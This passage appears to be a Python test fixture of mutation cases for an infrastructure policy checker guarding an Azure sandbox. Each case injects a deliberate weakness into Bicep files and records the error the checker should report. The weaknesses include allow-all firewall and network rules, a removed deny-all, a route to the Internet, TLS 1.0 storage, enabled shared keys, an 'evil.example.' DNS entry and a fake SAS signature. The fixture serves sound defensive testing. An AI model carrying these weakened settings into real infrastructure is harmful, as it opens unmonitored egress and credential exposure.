        "private_link", r"private endpoint registryEndpointIp is not main's endpoint IP: 10\.40\.0\.4"),
    "wiring-main-pe-subnet-prefix-default": (
        "main.bicep", "param privateEndpointSubnetPrefix string = '10.40.1.0/27'",
        "param privateEndpointSubnetPrefix string = '10.40.0.0/16'",
        "network", r"main parameters drifted: .*'privateEndpointSubnetPrefix': '10\.40\.0\.0/16'"),
    "wiring-env-shared-infrastructure-rg": (
        "main.bicep", "    infrastructureResourceGroupName: '${resourceGroupName}-aca-infra'\n",
        "    infrastructureResourceGroupName: 'rg-shared-platform'\n",
        "environment", r"environment infrastructure resource group drifted: cae-fap-agent-poc: rg-shared-platform"),
    # WI#24: the sandbox environment is wired like the gateway's, to its own subnet.
    "wiring-sandbox-env-on-gateway-subnet": (
        "main.bicep", "    infraSubnetId: network.outputs.sandboxSubnetId\n", "    infraSubnetId: network.outputs.infraSubnetId\n",
        "environment", r"cae-fap-sandbox environment subnet output is not the pinned subnet: infraSubnetId"),
    "wiring-gateway-env-on-sandbox-subnet": (
        "main.bicep", "    infraSubnetId: network.outputs.infraSubnetId\n", "    infraSubnetId: network.outputs.sandboxSubnetId\n",
        "environment", r"cae-fap-agent-poc environment subnet output is not the pinned subnet: sandboxSubnetId"),
    "wiring-sandbox-env-shares-gateway-infrastructure-rg": (
        "main.bicep", "    infrastructureResourceGroupName: '${resourceGroupName}-aca-sandbox-infra'\n",
        "    infrastructureResourceGroupName: '${resourceGroupName}-aca-infra'\n",
        "environment", r"environment infrastructure resource group drifted: cae-fap-sandbox: "),
    "wiring-gateway-destination-wider-than-static-ip": (
        "main.bicep", "? '${gatewayStaticIp}/32'", "? '${gatewayStaticIp}/24'",
        "network", r"gateway destination drifted: .*/24"),
    "wiring-gateway-destination-ignores-static-ip": (
        _Edits((("main.bicep", "var gatewayDestinationPrefix = empty(gatewayStaticIp)\n  ? infraSubnetPrefix\n",
                 "var gatewayDestinationPrefix = infraSubnetPrefix\nvar unusedGuard = empty(gatewayStaticIp)\n  ? infraSubnetPrefix\n"),)),
        None, None,
        "network", r"gateway destination drifted: \[parameters\('infraSubnetPrefix'\)\]"),
    # The static IP must lie inside the gateway subnet (S1): the guard is pinned exactly.
    "wiring-gateway-static-ip-guard-removed": (
        "main.bicep",
        "  : parseCidr('${gatewayStaticIp}/32').network != gatewayStaticIp\n"
        "      ? fail('gatewayStaticIp ${gatewayStaticIp} is not a canonical IPv4 address')\n"
        "      : parseCidr('${gatewayStaticIp}/${parseCidr(infraSubnetPrefix).cidr}').network == parseCidr(infraSubnetPrefix).network\n"
        "          ? '${gatewayStaticIp}/32'\n"
        "          : fail('gatewayStaticIp ${gatewayStaticIp} is outside the gateway subnet ${infraSubnetPrefix}')\n",
        "  : '${gatewayStaticIp}/32'\n",
        "network", r"gateway destination drifted: \[if\(empty\(parameters\('gatewayStaticIp'\)\), "
                   r"parameters\('infraSubnetPrefix'\), format\('\{0\}/32'"),
    "wiring-gateway-static-ip-guard-on-vnet": (
        "main.bicep",
        "      : parseCidr('${gatewayStaticIp}/${parseCidr(infraSubnetPrefix).cidr}').network == parseCidr(infraSubnetPrefix).network\n",
        "      : parseCidr('${gatewayStaticIp}/${parseCidr(vnetAddressPrefix).cidr}').network == parseCidr(vnetAddressPrefix).network\n",
        "network", r"gateway destination drifted: .*parseCidr\(parameters\('vnetAddressPrefix'\)\)"),
    "wiring-gateway-static-ip-canonical-check-removed": (
        "main.bicep",
        "  : parseCidr('${gatewayStaticIp}/32').network != gatewayStaticIp\n"
        "      ? fail('gatewayStaticIp ${gatewayStaticIp} is not a canonical IPv4 address')\n"
        "      : parseCidr('${gatewayStaticIp}/${parseCidr(infraSubnetPrefix).cidr}')",
        "  : parseCidr('${gatewayStaticIp}/${parseCidr(infraSubnetPrefix).cidr}')",
        "network", r"gateway destination drifted: \[if\(empty\(parameters\('gatewayStaticIp'\)\), "
                   r"parameters\('infraSubnetPrefix'\), if\(equals\(parseCidr\(format\('\{0\}/\{1\}'"),
    # Ordering (M2): the sandbox endpoint after the gateway's; the gateway DNS after the registries.
    "decoy-acr-sandbox-pe-parallel": (
        _Decoy("modules/acr.bicep"), "  dependsOn: [\n    privateEndpoint\n    dnsZoneGroup\n  ]\n", "",
        "private_link", r"sandbox private endpoint is not ordered after the gateway endpoint and its zone group"),
    "wiring-gateway-dns-parallel-to-acr": (
        "main.bicep", "  // whose policy gains this module's rule, through dnsResolverPolicyName.)\n  dependsOn: [\n    acr\n  ]\n",
        "  // whose policy gains this module's rule, through dnsResolverPolicyName.)\n",
        "gateway_dns", r"gateway DNS module is not ordered after the registries' module"),
    "wiring-gateway-destination-literal-to-network": (
        "main.bicep", "    gatewayDestinationPrefix: gatewayDestinationPrefix\n", "    gatewayDestinationPrefix: '10.40.0.0/16'\n",
        "network", r"network gateway destination is not main's: 10\.40\.0\.0/16"),
    "wiring-sandbox-endpoint-ip-is-gateway-endpoint-ip": (
        "main.bicep", "var sandboxRegistryEndpointIp = cidrHost(privateEndpointSubnetPrefix, 5)",
        "var sandboxRegistryEndpointIp = cidrHost(privateEndpointSubnetPrefix, 3)",
        "network", r"registry endpoint IPs drifted: .*'sandboxRegistryEndpointIp': .*, 3\)"),
    "wiring-main-sandbox-subnet-prefix-default": (
        "main.bicep", "param sandboxSubnetPrefix string = '10.40.2.0/26'", "param sandboxSubnetPrefix string = '10.40.0.0/16'",
        "network", r"main parameters drifted: .*'sandboxSubnetPrefix': '10\.40\.0\.0/16'"),
    # The gateway environment's private DNS: its own domain and static IP, the PoC VNet, nothing else.
    "wiring-gateway-dns-zone-from-sandbox-env": (
        "main.bicep", "    zoneName: environment.outputs.defaultDomain\n", "    zoneName: sandboxEnvironment.outputs.defaultDomain\n",
        "gateway_dns", r"gateway DNS zone name is not the gateway environment's: fap-poc-aca-sandbox-env"),
    "wiring-gateway-dns-record-to-sandbox-env": (
        "main.bicep", "    staticIp: environment.outputs.staticIp\n", "    staticIp: sandboxEnvironment.outputs.staticIp\n",
        "gateway_dns", r"gateway DNS record target is not the gateway environment's: fap-poc-aca-sandbox-env"),
    "wiring-gateway-dns-record-to-env-id": (
        "main.bicep", "    staticIp: environment.outputs.staticIp\n", "    staticIp: environment.outputs.id\n",
        "gateway_dns", r"gateway DNS record target is not the environment's staticIp: id = "),
    "wiring-gateway-dns-linked-to-other-vnet": (
        "main.bicep", "    staticIp: environment.outputs.staticIp\n    vnetId: network.outputs.vnetId\n",
        "    staticIp: environment.outputs.staticIp\n    vnetId: '/subscriptions/00000000-0000-0000-0000-000000000000/"
        "resourceGroups/rg-other/providers/Microsoft.Network/virtualNetworks/vnet-other'\n",
        "gateway_dns", r"gateway DNS zone is not linked to the PoC VNet: /subscriptions/.*vnet-other"),
    "decoy-gateway-dns-auto-registration": (
        _Decoy("modules/gatewayDns.bicep"), "    registrationEnabled: false", "    registrationEnabled: true",
        "gateway_dns", r"gateway DNS link drifted: .*'registrationEnabled': True"),
    "decoy-gateway-dns-extra-record": (
        _Decoy("modules/gatewayDns.bicep"), _APPEND, _DNS_EXTRA_RECORD,
        "gateway_dns", r"gateway DNS module drifted: .*'Microsoft.Network/privateDnsZones/A', 'Microsoft.Network/privateDnsZones/A'"),
    "decoy-gateway-dns-record-literal-ip": (
        _Decoy("modules/gatewayDns.bicep"), "        ipv4Address: staticIp", "        ipv4Address: '203.0.113.7'",
        "gateway_dns", r"gateway DNS record target is not a parameter: 203\.0\.113\.7"),
    "decoy-gateway-dns-record-not-wildcard": (
        _Decoy("modules/gatewayDns.bicep"), "  name: '*'\n", "  name: 'gateway'\n",
        "gateway_dns", r"gateway DNS record is not the zone's wildcard: "),
    # At most one app with ingress, in the gateway environment (WI#24 interim pin for the prefix rule).
    "decoy-env-second-ingress-app": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="environment"), _APPEND,
        (_INGRESS_APP % ("1", "1")) + (_INGRESS_APP % ("2", "2")),
        "gateway_ingress", r"gateway environment hosts 2 apps with ingress \(at most 1\)"),
    "decoy-sandbox-env-ingress-app": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="sandboxEnvironment"), _APPEND, _INGRESS_APP % ("1", "1"),
        "gateway_ingress", r"app with ingress outside the gateway environment: \{'cae-fap-sandbox'"),
    # The sandbox environment is checked like the gateway's (only its module is repointed here).
    "decoy-sandbox-env-external": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="sandboxEnvironment"), "      internal: true", "      internal: false",
        "environment", r"environment is not internal: cae-fap-sandbox"),
    "decoy-sandbox-env-mtls-disabled": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="sandboxEnvironment"), "      mtls: {\n        enabled: true",
        "      mtls: {\n        enabled: false",
        "environment", r"mTLS between apps is off: cae-fap-sandbox"),
    "decoy-sandbox-env-diag-console-logs-disabled": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="sandboxEnvironment"),
        "        category: 'ContainerAppConsoleLogs'\n        enabled: true",
        "        category: 'ContainerAppConsoleLogs'\n        enabled: false",
        "diagnostics", r"diagnostic log categories drifted: .*'ContainerAppConsoleLogs': False"),
    "wiring-network-prefix-not-main-param": (
        "main.bicep", "    subnetName: 'snet-aca-infra'\n    infraSubnetPrefix: infraSubnetPrefix\n",
        "    subnetName: 'snet-aca-infra'\n    infraSubnetPrefix: '10.40.0.0/16'\n",
        "network", r"network infraSubnetPrefix is not main's parameter: 10\.40\.0\.0/16"),
    "wiring-main-subnet-prefix-default": (
        "main.bicep", "param infraSubnetPrefix string = '10.40.0.0/24'", "param infraSubnetPrefix string = '10.40.0.0/16'",
        "network", r"main parameters drifted: .*'infraSubnetPrefix': '10\.40\.0\.0/16'"),
    "wiring-module-in-other-rg": (
        "main.bicep", "  name: 'fap-poc-logs'\n  scope: rg\n", "  name: 'fap-poc-logs'\n  scope: resourceGroup('rg-other')\n",
        "placement", r"module deployed outside the PoC resource group: fap-poc-logs"),
    "main-output-sas-url": (
        "main.bicep", _APPEND,
        "\noutput storageEndpoint string = 'https://fapstore.blob.${az.environment().suffixes.storage}/c?"
        "sv=2022-11-02&ss=b&srt=co&sp=rl&sig=bm90LWEtcmVhbC1zaWduYXR1cmU%3D'\n",
        "credentials", r"credential-shaped value: &sig="),
    "main-output-added": (
        "main.bicep", _APPEND, "\noutput debugInfo string = rg.id\n",
        "credentials", r"main outputs drifted: added \['debugInfo'\]"),
    # Source contract: silenced warnings, and modules outside infra/.
    "source-warning-suppressed-inline": (
        "modules/network.bicep", "param subnetName string\n",
        "param subnetName string\n\n#disable-next-line no-unused-params\nparam unusedSuppressed string = 'x'\n",
        "no_suppression", r"suppresses diagnostics: network.bicep: #disable-next-line"),
    "source-warning-suppressed-by-bicepconfig": (
        _Edits((("modules/network.bicep", "param subnetName string\n",
                 "param subnetName string\n\nparam unusedSuppressed string = 'x'\n"),
                ("bicepconfig.json", _APPEND, _SILENCING_BICEPCONFIG))), None, None,
        "no_suppression", r"bicepconfig.json can silence diagnostics: .*/infra/bicepconfig.json"),
    "source-outside-infra-region-literal": (
        _Decoy("modules/logAnalytics.bicep", outside=True), "  name: name\n  location: location\n",
        "  name: name\n  location: 'swedencentral'\n",
        "region_literals", r"logAnalyticsDecoy.bicep: hardcodes 'swedencentral'"),
    "source-outside-infra-credential": (
        _Decoy("modules/containerAppsEnv.bicep", outside=True), "      destination: 'azure-monitor'\n",
        "      destination: 'azure-monitor'\n      logAnalyticsConfiguration: {\n"
        "        customerId: 'not-a-real-id'\n      }\n",
        "source_credentials", r"containerAppsEnvDecoy.bicep: credential-shaped property"),
    # ---- WI#16: firewall (application rules per subnet, deny-all last, public IPs only on it)
    "decoy-firewall-wildcard-over-customer-zone": (
        _Decoy("modules/firewall.bicep"), "  'acs-mirror.azureedge.net'\n]\n", "  'acs-mirror.azureedge.net'\n  '*.azurefd.net'\n]\n",
        "firewall", r"wildcard FQDN over a customer-nameable zone: \*\.azurefd\.net"),
    "decoy-firewall-extra-application-rule": (
        _Decoy("modules/firewall.bicep"), "            targetFqdns: platformFqdns\n          }\n",
        "            targetFqdns: platformFqdns\n          }\n          {\n            ruleType: 'ApplicationRule'\n"
        "            name: 'sandbox-extra'\n            sourceAddresses: [\n              sandboxSubnetPrefix\n            ]\n"
        "            protocols: [\n              {\n                protocolType: 'Https'\n                port: 443\n"
        "              }\n            ]\n            targetFqdns: [\n              'example.com'\n            ]\n          }\n",
        "firewall", r"firewall rules drifted: rcg-platform: .*'sandbox-extra'"),
    "decoy-firewall-sandbox-gets-entra": (
        _Decoy("modules/firewall.bicep"), "            sourceAddresses: [\n              infraSubnetPrefix\n            ]\n",
        "            sourceAddresses: [\n              sandboxSubnetPrefix\n            ]\n",
        "firewall", r"firewall rules drifted: rcg-platform: .*'gateway-aca-platform': \(\('<sandbox>',\)"),
    "firewall-deny-all-removed": (
        _Edits((("modules/firewall.bicep", "// After the other groups (one at a time, as above).\n"
                 "resource denyAll", "/* deny-all removed\nresource denyAll"),
                ("modules/firewall.bicep", "// After every rule collection group, so the firewall never passes traffic without them.",
                 "*/\n// After every rule collection group, so the firewall never passes traffic without them."),
                ("modules/firewall.bicep", "    buildRules\n    denyAll\n  ]", "    buildRules\n  ]"))), None, None,
        "firewall", r"firewall rule collection groups drifted: \['rcg-build', 'rcg-platform'\]"),
    "decoy-firewall-deny-all-allows": (
        _Decoy("modules/firewall.bicep"), "        action: {\n          type: 'Deny'\n        }",
        "        action: {\n          type: 'Allow'\n        }",
        "firewall", r"firewall allow rule deny-all targets every FQDN"),
    "decoy-firewall-network-rule": (
        _Decoy("modules/firewall.bicep"),
        "      {\n        ruleCollectionType: 'FirewallPolicyFilterRuleCollection'\n        name: 'gateway-platform'\n",
        "      {\n        ruleCollectionType: 'FirewallPolicyFilterRuleCollection'\n        name: 'sandbox-network'\n"
        "        priority: 105\n        action: {\n          type: 'Allow'\n        }\n        rules: [\n          {\n"
        "            ruleType: 'NetworkRule'\n            name: 'sandbox-any'\n            sourceAddresses: [\n"
        "              sandboxSubnetPrefix\n            ]\n            destinationAddresses: [\n              '*'\n"
        "            ]\n            destinationPorts: [\n              '*'\n            ]\n            ipProtocols: [\n"
        "              'Any'\n            ]\n          }\n        ]\n      }\n"
        "      {\n        ruleCollectionType: 'FirewallPolicyFilterRuleCollection'\n        name: 'gateway-platform'\n",
        "firewall", r"firewall rule sandbox-any is not an application rule: NetworkRule"),
    "decoy-firewall-sku-standard": (
        _Decoy("modules/firewall.bicep"), "      name: 'AZFW_VNet'\n      tier: 'Basic'", "      name: 'AZFW_VNet'\n      tier: 'Standard'",
        "firewall", r"firewall SKU drifted: .*'Standard'"),
    "decoy-firewall-threat-intel-off": (
        _Decoy("modules/firewall.bicep"), "    threatIntelMode: 'Alert'", "    threatIntelMode: 'Off'",
        "firewall", r"firewall policy drifted: .*'threatIntelMode': 'Off'"),
    "decoy-firewall-mgmt-public-ip-elsewhere": (
        _Decoy("modules/firewall.bicep"), "          id: managementPublicIp.id\n",
        "          id: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/"
        "Microsoft.Network/publicIPAddresses/pip-other'\n",
        "firewall", r"public IP not attached to the firewall: .*pip-\{0\}-mgmt"),
    "public-ip-elsewhere": (
        "modules/network.bicep", _APPEND, _PUBLIC_IP,
        "firewall", r"public IPs drifted: .*'pip-sneaky', False"),
    "decoy-firewall-private-ip-guard-removed": (
        _Decoy("modules/firewall.bicep"),
        "output privateIp string = privateIp == expectedPrivateIp\n  ? privateIp\n"
        "  : fail('firewall private IP ${privateIp} is not the routes\\' next hop ${expectedPrivateIp}')\n",
        "output privateIp string = privateIp\n",
        "firewall", r"firewall private IP guard drifted"),
    "wiring-firewall-on-sandbox-subnet": (
        "main.bicep", "    firewallSubnetId: network.outputs.firewallSubnetId\n", "    firewallSubnetId: network.outputs.sandboxSubnetId\n",
        "firewall", r"firewall data subnet output is not the pinned subnet: sandboxSubnetId"),
    "wiring-firewall-expected-ip-literal": (
        "main.bicep", "    expectedPrivateIp: firewallPrivateIp\n", "    expectedPrivateIp: '10.40.3.5'\n",
        "firewall", r"firewall expectedPrivateIp is not main's: 10\.40\.3\.5"),
    # ---- WI#16: route tables (default to the firewall, registry endpoints direct, nothing wider)
    "decoy-network-route-removed": (
        _Decoy("modules/network.bicep"),
        "      {\n        name: 'registry-endpoint-direct'\n        properties: {\n"
        "          addressPrefix: '${sandboxRegistryEndpointIp}/32'\n          nextHopType: 'VnetLocal'\n        }\n      }\n", "",
        "routes", r"route table rt-fap-aca-sandbox routes drifted"),
    "decoy-network-route-widened-over-registry-endpoints": (
        _Decoy("modules/network.bicep"), "        name: 'registry-endpoint-direct'\n        properties: {\n"
        "          addressPrefix: '${sandboxRegistryEndpointIp}/32'\n          nextHopType: 'VnetLocal'\n",
        "        name: 'registry-endpoint-direct'\n        properties: {\n"
        "          addressPrefix: privateEndpointSubnetPrefix\n          nextHopType: 'VirtualAppliance'\n"
        "          nextHopIpAddress: firewallPrivateIp\n",
        "routes", r"route table rt-fap-aca-sandbox routes drifted: .*privateEndpointSubnetPrefix"),
    "decoy-network-default-route-removed": (
        _Decoy("modules/network.bicep"),
        "  name: routeTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: true\n"
        "    routes: [\n      {\n        name: 'default-to-firewall'\n        properties: {\n          addressPrefix: '0.0.0.0/0'\n"
        "          nextHopType: 'VirtualAppliance'\n          nextHopIpAddress: firewallPrivateIp\n        }\n      }\n",
        "  name: routeTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: true\n"
        "    routes: [\n",
        "routes", r"route table rt-fap-aca-infra routes drifted"),
    "decoy-network-default-route-to-internet": (
        _Decoy("modules/network.bicep"),
        "  name: sandboxRouteTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: true\n"
        "    routes: [\n      {\n        name: 'default-to-firewall'\n        properties: {\n          addressPrefix: '0.0.0.0/0'\n"
        "          nextHopType: 'VirtualAppliance'\n          nextHopIpAddress: firewallPrivateIp\n",
        "  name: sandboxRouteTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: true\n"
        "    routes: [\n      {\n        name: 'default-to-firewall'\n        properties: {\n          addressPrefix: '0.0.0.0/0'\n"
        "          nextHopType: 'Internet'\n",
        "routes", r"route table rt-fap-aca-sandbox routes drifted: .*'Internet'"),
    "decoy-network-route-propagation-on": (
        _Decoy("modules/network.bicep"),
        "  name: sandboxRouteTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: true",
        "  name: sandboxRouteTableName\n  location: location\n  tags: tags\n  properties: {\n    disableBgpRoutePropagation: false",
        "routes", r"route table rt-fap-aca-sandbox propagates gateway routes"),
    "wiring-firewall-private-ip-index": (
        "main.bicep", "var firewallPrivateIp = cidrHost(firewallSubnetPrefix, 3)", "var firewallPrivateIp = cidrHost(firewallSubnetPrefix, 4)",
        "routes", r"firewall private IP drifted: \[cidrHost\(parameters\('firewallSubnetPrefix'\), 4\)\]"),
    "wiring-network-firewall-ip-literal": (
        "main.bicep", "    firewallPrivateIp: firewallPrivateIp\n", "    firewallPrivateIp: '10.40.3.5'\n",
        "routes", r"network firewallPrivateIp is not main's: 10\.40\.3\.5"),
    # ---- WI#16: subnets (route table per ACA subnet; firewall subnets bare)
    "decoy-network-sandbox-route-table-detached": (
        _Decoy("modules/network.bicep"), "          routeTable: {\n            id: sandboxRouteTable.id\n          }\n", "",
        "network", r"subnet properties drifted: snet-aca-sandbox"),
    "decoy-network-gateway-route-table-on-sandbox-subnet": (
        _Decoy("modules/network.bicep"), "            id: sandboxRouteTable.id\n", "            id: routeTable.id\n",
        "network", r"subnet snet-aca-sandbox route table drifted: .*'routeTableName'"),
    "decoy-network-firewall-subnet-nsg": (
        _Decoy("modules/network.bicep"),
        "        name: 'AzureFirewallSubnet'\n        properties: {\n          addressPrefix: firewallSubnetPrefix\n",
        "        name: 'AzureFirewallSubnet'\n        properties: {\n          addressPrefix: firewallSubnetPrefix\n"
        "          networkSecurityGroup: {\n            id: sandboxNsg.id\n          }\n",
        "network", r"firewall subnet AzureFirewallSubnet drifted"),
    "decoy-network-firewall-mgmt-subnet-route-table": (
        _Decoy("modules/network.bicep"),
        "        name: 'AzureFirewallManagementSubnet'\n        properties: {\n          addressPrefix: firewallManagementSubnetPrefix\n",
        "        name: 'AzureFirewallManagementSubnet'\n        properties: {\n          addressPrefix: firewallManagementSubnetPrefix\n"
        "          routeTable: {\n            id: sandboxRouteTable.id\n          }\n",
        "network", r"firewall subnet AzureFirewallManagementSubnet drifted"),
    "wiring-main-firewall-subnet-prefix-default": (
        "main.bicep", "param firewallSubnetPrefix string = '10.40.3.0/26'", "param firewallSubnetPrefix string = '10.40.3.0/24'",
        "network", r"main parameters drifted: .*'firewallSubnetPrefix': '10\.40\.3\.0/24'"),
    # ---- WI#16: DNS resolver policy (`.` Block, exact allowlist, parent rule, linked, in order)
    "dns-policy-unlinked": (
        _Edits((("modules/dnsPolicy.bicep", "// After both rules: the link puts the policy into force for the whole VNet.\n"
                 "resource vnetLink", "/* link removed\nresource vnetLink"),
                ("modules/dnsPolicy.bicep", "resource diagnostics 'Microsoft.Insights/diagnosticSettings@2021-05-01-preview' = {",
                 "*/\nresource diagnostics 'Microsoft.Insights/diagnosticSettings@2021-05-01-preview' = {"))), None, None,
        "dns_policy", r"DNS policy has 0 VNet links"),
    "decoy-dns-block-all-alert": (
        _Decoy("modules/dnsPolicy.bicep"), "      actionType: 'Block'", "      actionType: 'Alert'",
        "dns_policy", r"'\.' is not Block: Alert \(block-all\)"),
    "decoy-dns-block-all-allow": (
        _Decoy("modules/dnsPolicy.bicep"), "      actionType: 'Block'", "      actionType: 'Allow'",
        "dns_policy", r"'\.' is not Block: Allow \(block-all\)"),
    "decoy-dns-block-all-disabled": (
        _Decoy("modules/dnsPolicy.bicep"), "        id: blockList.id\n      }\n    ]\n    dnsSecurityRuleState: 'Enabled'",
        "        id: blockList.id\n      }\n    ]\n    dnsSecurityRuleState: 'Disabled'",
        "dns_policy", r"DNS rule block-all is not enabled: Disabled"),
    "decoy-dns-parent-entry-azurecr-io": (
        _Decoy("modules/dnsPolicy.bicep"), "      'privatelink.azurecr.io.'\n", "      'privatelink.azurecr.io.'\n      'azurecr.io.'\n",
        "dns_policy", r"DNS allowlist entry 'azurecr\.io\.' is or contains the customer-nameable zone azurecr\.io"),
    "decoy-dns-wildcard-entry": (
        _Decoy("modules/dnsPolicy.bicep"), "      'privatelink.azurecr.io.'\n", "      'privatelink.azurecr.io.'\n      '*.example.com.'\n",
        "dns_policy", r"DNS allowlist entry is not an exact name: '\*\.example\.com\.'"),
    "decoy-dns-allowlist-extra-name": (
        _Decoy("modules/dnsPolicy.bicep"), "      'privatelink.azurecr.io.'\n", "      'privatelink.azurecr.io.'\n      'example.com.'\n",
        "dns_policy", r"DNS allowlist drifted: .*'example\.com\.'"),
    "decoy-dns-link-before-rules": (
        _Decoy("modules/dnsPolicy.bicep"), "  dependsOn: [\n    allowPlatform\n    blockAll\n  ]\n", "",
        "dns_policy", r"DNS policy link is not ordered after its rules"),
    "decoy-gateway-dns-allow-gateway-alert": (
        _Decoy("modules/gatewayDns.bicep"), "      actionType: 'Allow'", "      actionType: 'Alert'",
        "dns_policy", r"DNS rule allow-gateway is Alert"),
    "decoy-gateway-dns-list-literal": (
        _Decoy("modules/gatewayDns.bicep"), "      '${zoneName}.'\n", "      'evil.example.'\n",
        "dns_policy", r"DNS gateway list drifted: \['evil\.example\.'\]"),
    "wiring-dns-policy-linked-to-other-vnet": (
        "main.bicep", "    vnetId: network.outputs.vnetId\n    gatewayRegistryName:",
        "    vnetId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/"
        "Microsoft.Network/virtualNetworks/vnet-other'\n    gatewayRegistryName:",
        "dns_policy", r"DNS policy is not linked to the PoC VNet: /subscriptions/.*vnet-other"),
    "wiring-dns-registry-name-literal": (
        "main.bicep", "    gatewayRegistryName: 'acrfapagentpoc${suffix}'\n", "    gatewayRegistryName: 'acrfapother'\n",
        "dns_policy", r"DNS policy gatewayRegistryName is not the registry's name: acrfapother"),
    "wiring-dns-policy-parallel-to-acr": (
        "main.bicep", "    logAnalyticsWorkspaceId: egressLogs.outputs.id\n  }\n  dependsOn: [\n    acr\n  ]\n",
        "    logAnalyticsWorkspaceId: egressLogs.outputs.id\n  }\n",
        "dns_policy", r"DNS policy module is not ordered after the registries' module"),
    "wiring-gateway-env-before-dns-policy": (
        "main.bicep", "    infrastructureResourceGroupName: '${resourceGroupName}-aca-infra'\n  }\n"
        "  // Both egress layers are in force before the environment exists (WI#16).\n  dependsOn: [\n    firewall\n    dnsPolicy\n  ]\n",
        "    infrastructureResourceGroupName: '${resourceGroupName}-aca-infra'\n  }\n"
        "  // Both egress layers are in force before the environment exists (WI#16).\n  dependsOn: [\n    firewall\n  ]\n",
        "dns_policy", r"environment cae-fap-agent-poc is not ordered after the DNS policy"),
    "wiring-sandbox-env-before-firewall": (
        "main.bicep", "    infrastructureResourceGroupName: '${resourceGroupName}-aca-sandbox-infra'\n  }\n"
        "  // Both egress layers are in force before the environment exists (WI#16).\n  dependsOn: [\n    firewall\n    dnsPolicy\n  ]\n",
        "    infrastructureResourceGroupName: '${resourceGroupName}-aca-sandbox-infra'\n  }\n"
        "  // Both egress layers are in force before the environment exists (WI#16).\n  dependsOn: [\n    dnsPolicy\n  ]\n",
        "dns_policy", r"environment cae-fap-sandbox is not ordered after the firewall"),
    # ---- WI#16: flow log (sandbox subnet, Network Watcher RG only) and its storage
    "wiring-flow-log-on-gateway-subnet": (
        "main.bicep", "    targetSubnetId: network.outputs.sandboxSubnetId\n", "    targetSubnetId: network.outputs.infraSubnetId\n",
        "flow_logs", r"flow log subnet output is not the pinned subnet: infraSubnetId"),
    "wiring-flow-log-storage-literal": (
        "main.bicep", "    storageAccountId: flowLogStorage.outputs.id\n",
        "    storageAccountId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/"
        "Microsoft.Storage/storageAccounts/stother'\n",
        "flow_logs", r"flow log storage is not wired from the storage module: /subscriptions/"),
    "decoy-flow-log-disabled": (
        _Decoy("modules/flowLogs.bicep"), "    enabled: true\n    // Version 2", "    enabled: false\n    // Version 2",
        "flow_logs", r"flow log drifted: .*'enabled': False"),
    "decoy-flow-log-traffic-analytics": (
        _Decoy("modules/flowLogs.bicep"), "    enabled: true\n    // Version 2",
        "    flowAnalyticsConfiguration: {\n      networkWatcherFlowAnalyticsConfiguration: {\n        enabled: true\n"
        "        workspaceResourceId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/"
        "providers/Microsoft.OperationalInsights/workspaces/law-other'\n      }\n    }\n    enabled: true\n    // Version 2",
        "flow_logs", r"flow log drifted: .*'flowAnalyticsConfiguration'"),
    "decoy-flow-log-short-retention": (
        _Decoy("modules/flowLogs.bicep"), "param retentionDays int = 30", "param retentionDays int = 1",
        "flow_logs", r"flow log retention drifted: .*'defaultValue': 1"),
    "decoy-storage-network-acl-allow": (
        _Decoy("modules/flowLogStorage.bicep"), "      defaultAction: 'Deny'", "      defaultAction: 'Allow'",
        "flow_logs", r"flow-log storage drifted: .*'defaultAction': 'Allow'"),
    "decoy-storage-tls-1-0": (
        _Decoy("modules/flowLogStorage.bicep"), "    minimumTlsVersion: 'TLS1_2'", "    minimumTlsVersion: 'TLS1_0'",
        "flow_logs", r"flow-log storage drifted: .*'minimumTlsVersion': 'TLS1_0'"),
    "decoy-storage-shared-key-on": (
        _Decoy("modules/flowLogStorage.bicep"), "    allowSharedKeyAccess: false", "    allowSharedKeyAccess: true",
        "credentials", r"credential-shaped property: allowSharedKeyAccess on \[parameters\('name'\)\]"),
    "source-storage-shared-key-on": (
        "modules/flowLogStorage.bicep", "    allowSharedKeyAccess: false", "    allowSharedKeyAccess: true",
        "source_credentials", r"flowLogStorage.bicep: credential-shaped property"),
    "wiring-flow-log-in-poc-rg": (
        "main.bicep", "  scope: resourceGroup(networkWatcherResourceGroupName)\n", "  scope: rg\n",
        "placement", r"flow-log module is not in the Network Watcher resource group: fap-poc-flow-logs"),
    "wiring-logs-module-in-network-watcher-rg": (
        "main.bicep", "  name: 'fap-poc-logs'\n  scope: rg\n", "  name: 'fap-poc-logs'\n  scope: resourceGroup(networkWatcherResourceGroupName)\n",
        "placement", r"module deployed outside the PoC resource group: fap-poc-logs -> NetworkWatcherRG declares"),
    # ---- WI#16: the probe job (the only job; sandbox environment; no identity; digest-pinned)
    "decoy-probe-job-identity": (
        _Decoy("modules/probeJob.bicep"), "  tags: tags\n  properties: {\n    environmentId: environmentId",
        "  tags: tags\n  identity: {\n    type: 'SystemAssigned'\n  }\n  properties: {\n    environmentId: environmentId",
        "probe_job", r"probe job carries an identity: \{'type': 'SystemAssigned'\}"),
    "decoy-probe-job-unpinned-image": (
        _Decoy("modules/probeJob.bicep"),
        "var image = 'mcr.microsoft.com/azurelinux/base/core@sha256:d739e9f630a2e7d5ec02f88b8c5e567b8f44282a98dcb28072be33d859dbaa31'",
        "var image = 'mcr.microsoft.com/azurelinux/base/core:3.0'",
        "probe_job", r"probe job image is not pinned by digest: mcr\.microsoft\.com/azurelinux/base/core:3\.0"),
    "decoy-probe-job-other-digest": (
        _Decoy("modules/probeJob.bicep"),
        "@sha256:d739e9f630a2e7d5ec02f88b8c5e567b8f44282a98dcb28072be33d859dbaa31'",
        "@sha256:83b8ecd1ff508ed8e0fa4f72a98c59dd12e979fc878f2052548e76dbb122acbc'",
        "probe_job", r"probe job image drifted: .*83b8ecd1"),
    "decoy-probe-job-registry-credential": (
